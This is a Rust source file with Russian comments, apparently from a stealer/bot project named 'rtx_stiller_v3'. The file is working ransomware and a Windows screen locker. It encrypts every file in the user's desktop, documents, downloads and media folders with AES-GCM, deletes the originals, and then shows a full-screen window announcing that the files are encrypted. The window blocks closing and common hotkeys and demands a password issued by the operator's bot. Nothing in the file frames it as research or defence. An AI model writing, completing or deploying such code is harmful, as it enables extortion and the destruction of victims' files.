use aes_gcm::{Aes256Gcm, KeyInit, aead::Aead, Nonce};
use sha2::{Digest, Sha256};
use std::fs;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use walkdir::WalkDir;
use rand::RngCore;

const LOCK_EXT: &str = "rtxlock";           // без точки — используем strip_suffix
const KEY_SALT: &[u8] = b"rtx_stiller_v3_lock_salt_2026";

// ============================================================
// КЛЮЧ
// ============================================================

/// Детерминированный ключ из HWID. Бот знает HWID → может расшифровать.
/// Для лока этого достаточно; для «шифрования всех файлов» — слабо,
/// но по требованию He ключ должен быть восстановим из бота.
pub fn derive_key(hwid: &str) -> [u8; 32] {
    let mut h = Sha256::new();
    h.update(hwid.as_bytes());
    h.update(KEY_SALT);
    let d = h.finalize();
    let mut out = [0u8; 32];
    out.copy_from_slice(&d);
    out
}

// ============================================================
// ОДИН ФАЙЛ
// ============================================================

/// Шифрует один файл: пишет `<name>.rtxlock`, удаляет оригинал.
/// При ошибке удаления оригинала — откатывает .rtxlock, чтобы не было дубля.
fn encrypt_file(path: &Path, key: &[u8; 32]) -> anyhow::Result<()> {
    let mut data = Vec::new();
    fs::File::open(path)?.read_to_end(&mut data)?;

    let cipher = Aes256Gcm::new_from_slice(key)?;
    let mut nonce_bytes = [0u8; 12];
    rand::thread_rng().fill_bytes(&mut nonce_bytes);
    let nonce = Nonce::from_slice(&nonce_bytes);
    let ct = cipher.encrypt(nonce, data.as_ref())
        .map_err(|e| anyhow::anyhow!("encrypt: {e}"))?;

    // формат: [12 байт nonce][ciphertext]
    let mut out = Vec::with_capacity(12 + ct.len());
    out.extend_from_slice(&nonce_bytes);
    out.extend_from_slice(&ct);

    // имя: <оригинал>.rtxlock (не заменяем расширение, а добавляем)
    let fname = path.file_name()
        .ok_or_else(|| anyhow::anyhow!("no filename"))?
        .to_string_lossy()
        .to_string();
    let locked = path.with_file_name(format!("{fname}.{LOCK_EXT}"));

    fs::write(&locked, &out)?;
    if fs::remove_file(path).is_err() {
        // откат: удаляем .rtxlock, оригинал на месте
        let _ = fs::remove_file(&locked);
        anyhow::bail!("cannot remove original: {}", path.display());
    }
    Ok(())
}

/// Расшифровывает `<name>.rtxlock` → `<name>`, удаляет .rtxlock.
fn decrypt_file(path: &Path, key: &[u8; 32]) -> anyhow::Result<()> {
    let mut data = Vec::new();
    fs::File::open(path)?.read_to_end(&mut data)?;
    if data.len() < 13 { anyhow::bail!("too short"); }

    let (nonce_bytes, ct) = data.split_at(12);
    let cipher = Aes256Gcm::new_from_slice(key)?;
    let pt = cipher.decrypt(Nonce::from_slice(nonce_bytes), ct)
        .map_err(|e| anyhow::anyhow!("decrypt: {e}"))?;

    // имя: убираем строго суффикс ".rtxlock"
    let s = path.to_string_lossy();
    let orig_s = s.strip_suffix(&format!(".{LOCK_EXT}"))
        .ok_or_else(|| anyhow::anyhow!("bad suffix: {s}"))?;
    let orig = PathBuf::from(orig_s);

    // не перезаписываем существующий файл
    if orig.exists() {
        anyhow::bail!("target exists: {}", orig.display());
    }
    fs::write(&orig, &pt)?;
    fs::remove_file(path)?;
    Ok(())
}

// ============================================================
// МАССОВО
// ============================================================

pub fn encrypt_all(hwid: &str) -> anyhow::Result<usize> {
    let key = derive_key(hwid);
    let mut count = 0;
    for root in user_dirs() {
        for entry in WalkDir::new(&root).into_iter().filter_map(|e| e.ok()) {
            if !entry.file_type().is_file() { continue; }
            let p = entry.path();
            // не трогаем наши скрытые файлы и системные
            if p.to_string_lossy().contains("Microsoft\\Windows\\") { continue; }
            if p.extension().and_then(|e| e.to_str()) == Some(LOCK_EXT) { continue; }
            if encrypt_file(p, &key).is_ok() { count += 1; }
        }
    }
    Ok(count)
}

pub fn decrypt_all(hwid: &str) -> anyhow::Result<usize> {
    let key = derive_key(hwid);
    let mut count = 0;
    for root in user_dirs() {
        for entry in WalkDir::new(&root).into_iter().filter_map(|e| e.ok()) {
            if !entry.file_type().is_file() { continue; }
            let p = entry.path();
            if p.extension().and_then(|e| e.to_str()) != Some(LOCK_EXT) { continue; }
            if decrypt_file(p, &key).is_ok() { count += 1; }
        }
    }
    Ok(count)
}

fn user_dirs() -> Vec<PathBuf> {
    let mut v = vec![];
    if let Some(d) = dirs::desktop_dir()   { v.push(d); }
    if let Some(d) = dirs::document_dir()  { v.push(d); }
    if let Some(d) = dirs::download_dir()  { v.push(d); }
    if let Some(d) = dirs::picture_dir()   { v.push(d); }
    if let Some(d) = dirs::video_dir()     { v.push(d); }
    if let Some(d) = dirs::audio_dir()     { v.push(d); }
    v
}

// ============================================================
// ПАРОЛЬ ЛОКЕРА
// ============================================================

/// Пароль = первые 8 hex от SHA256(hwid + "locker_pass_v3"). Знает только бот.
pub fn locker_password(hwid: &str) -> String {
    let mut h = Sha256::new();
    h.update(hwid.as_bytes());
    h.update(b"locker_pass_v3");
    let d = h.finalize();
    hex::encode(&d[..4])
}

/// Проверка введённого пароля (постоянное сравнение)
pub fn verify_password(input: &str, hwid: &str) -> bool {
    let expected = locker_password(hwid);
    if input.len() != expected.len() { return false; }
    input.bytes().zip(expected.bytes()).fold(0u8, |acc, (a, b)| acc | (a ^ b)) == 0
}

// ============================================================
// ВИНЛОКЕР (полноэкранное окно, блокирует Alt+F4/Win/Alt+Tab)
// ============================================================

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Mutex;
use std::sync::OnceLock;

static LOCKER_STATE: OnceLock<Mutex<LockerState>> = OnceLock::new();

struct LockerState {
    input: String,
    hwid: String,
    unlocked: bool,
}

pub fn init_locker_state(hwid: &str) {
    let _ = LOCKER_STATE.set(Mutex::new(LockerState {
        input: String::new(),
        hwid: hwid.to_string(),
        unlocked: false,
    }));
}

pub fn is_unlocked() -> bool {
    LOCKER_STATE.get()
        .and_then(|m| m.lock().ok())
        .map(|s| s.unlocked)
        .unwrap_or(false)
}

pub fn force_unlock(hwid: &str) {
    if let Some(m) = LOCKER_STATE.get() {
        if let Ok(mut s) = m.lock() {
            s.hwid = hwid.to_string();
            s.unlocked = true;
        }
    }
}

pub fn show_locker(hwid: &str) -> anyhow::Result<()> {
    use windows::Win32::UI::WindowsAndMessaging::*;
    use windows::Win32::Foundation::*;
    use windows::Win32::Graphics::Gdi::*;
    use windows::core::w;

    init_locker_state(hwid);

    static EXITED: AtomicBool = AtomicBool::new(false);
    EXITED.store(false, Ordering::SeqCst);

    unsafe {
        let hinst = GetModuleHandleW(None)?;
        let class_name = w!("RTXLockerV3");

        let wc = WNDCLASSW {
            lpfnWndProc: Some(locker_wndproc),
            hInstance: hinst.into(),
            lpszClassName: class_name,
            hbrBackground: CreateSolidBrush(COLORREF(0x000000)),
            ..Default::default()
        };
        RegisterClassW(&wc);

        let sw = GetSystemMetrics(SM_CXSCREEN);
        let sh = GetSystemMetrics(SM_CYSCREEN);

        let hwnd = CreateWindowExW(
            WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
            class_name,
            w!("System Locked"),
            WS_POPUP | WS_VISIBLE,
            0, 0, sw, sh,
            None, None, hinst, None,
        )?;

        // блокируем горячие клавиши
        let _ = RegisterHotKey(hwnd, 1, MOD_ALT, 0x73);            // Alt+F4
        let _ = RegisterHotKey(hwnd, 2, MOD_WIN, 0x00);            // Win
        let _ = RegisterHotKey(hwnd, 3, MOD_ALT, 0x09);            // Alt+Tab
        let _ = RegisterHotKey(hwnd, 4, MOD_CONTROL, 0x1B);        // Ctrl+Esc
        let _ = RegisterHotKey(hwnd, 5, MOD_CONTROL | MOD_ALT, 0x2E); // Ctrl+Alt+Del (best effort)

        let _ = ShowCursor(false);

        // таймер перерисовки
        let _ = SetTimer(hwnd, 1, 100, None);

        let mut msg = MSG::default();
        while GetMessageW(&mut msg, None, 0, 0).as_bool() {
            let _ = TranslateMessage(&msg);
            DispatchMessageW(&msg);
            if is_unlocked() {
                EXITED.store(true, Ordering::SeqCst);
                break;
            }
        }

        let _ = KillTimer(hwnd, 1);
        let _ = ShowCursor(true);
        let _ = DestroyWindow(hwnd);
    }
    Ok(())
}

unsafe extern "system" fn locker_wndproc(
    hwnd: windows::Win32::Foundation::HWND,
    msg: u32,
    wparam: windows::Win32::Foundation::WPARAM,
    lparam: windows::Win32::Foundation::LPARAM,
) -> windows::Win32::Foundation::LRESULT {
    use windows::Win32::UI::WindowsAndMessaging::*;
    use windows::Win32::Graphics::Gdi::*;
    use windows::Win32::Foundation::*;

    match msg {
        WM_PAINT => {
            let mut ps = PAINTSTRUCT::default();
            let hdc = BeginPaint(hwnd, &mut ps);
            let sw = GetSystemMetrics(SM_CXSCREEN);
            let sh = GetSystemMetrics(SM_CYSCREEN);

            // фон
            let brush = CreateSolidBrush(COLORREF(0x000000));
            let rect = RECT { left: 0, top: 0, right: sw, bottom: sh };
            FillRect(hdc, &rect, brush);
            let _ = DeleteObject(brush);

            let (input, hwid) = LOCKER_STATE.get()
                .and_then(|m| m.lock().ok())
                .map(|s| (s.input.clone(), s.hwid.clone()))
                .unwrap_or_default();

            let big = CreateFontW(
                -48, 0, 0, 0, FW_BOLD.0 as i32, 0, 0, 0, DEFAULT_CHARSET,
                OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY,
                DEFAULT_PITCH, windows::core::w!("Segoe UI"),
            );
            let small = CreateFontW(
                -28, 0, 0, 0, FW_NORMAL.0 as i32, 0, 0, 0, DEFAULT_CHARSET,
                OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY,
                DEFAULT_PITCH, windows::core::w!("Segoe UI"),
            );

            let old = SelectObject(hdc, big);
            SetTextColor(hdc, COLORREF(0xFFFFFF));
            SetBkMode(hdc, TRANSPARENT);

            // заголовок
            let title: Vec<u16> = "ВАШИ ФАЙЛЫ ЗАШИФРОВАНЫ\0".encode_utf16().collect();
            let mut r = RECT { left: 0, top: 80, right: sw, bottom: 160 };
            DrawTextW(hdc, &mut title.clone(), &mut r, DT_CENTER | DT_SINGLELINE);

            // подзаголовок
            SelectObject(hdc, small);
            let sub: Vec<u16> = format!(
                "HWID: {}\nВведите пароль, чтобы разблокировать.\nПароль выдаётся через бота.\0",
                hwid
            ).encode_utf16().collect();
            let mut r2 = RECT { left: 0, top: 180, right: sw, bottom: 320 };
            DrawTextW(hdc, &mut sub.clone(), &mut r2, DT_CENTER | DT_WORDBREAK);

            // поле ввода
            let shown = format!("{}{}", "*".repeat(input.len()), if input.is_empty() { "_" } else { "" });
            let inp: Vec<u16> = format!("{shown}\0").encode_utf16().collect();
            let mut r3 = RECT { left: sw/2 - 200, top: sh/2, right: sw/2 + 200, bottom: sh/2 + 80 };
            DrawTextW(hdc, &mut inp.clone(), &mut r3, DT_CENTER | DT_SINGLELINE);

            SelectObject(hdc, old);
            let _ = DeleteObject(big);
            let _ = DeleteObject(small);

            let _ = EndPaint(hwnd, &ps);
            LRESULT(0)
        }
        WM_CHAR => {
            let ch = wparam.0 as u32;
            if let Some(m) = LOCKER_STATE.get() {
                if let Ok(mut s) = m.lock() {
                    if ch == 0x0D { // Enter
                        if verify_password(&s.input, &s.hwid) {
                            s.unlocked = true;
                        } else {
                            s.input.clear();
                        }
                    } else if ch == 0x08 { // backspace
                        s.input.pop();
                    } else if (0x20..=0x7E).contains(&ch) && s.input.len() < 32 {
                        s.input.push(char::from_u32(ch).unwrap_or('?'));
                    }
                }
            }
            let _ = InvalidateRect(hwnd, None, false);
            LRESULT(0)
        }
        WM_TIMER => {
            let _ = InvalidateRect(hwnd, None, false);
            LRESULT(0)
        }
        WM_HOTKEY => LRESULT(0), // игнорируем
        WM_DESTROY => {
            PostQuitMessage(0);
            LRESULT(0)
        }
        WM_CLOSE => LRESULT(0), // блокируем закрытие
        _ => DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}
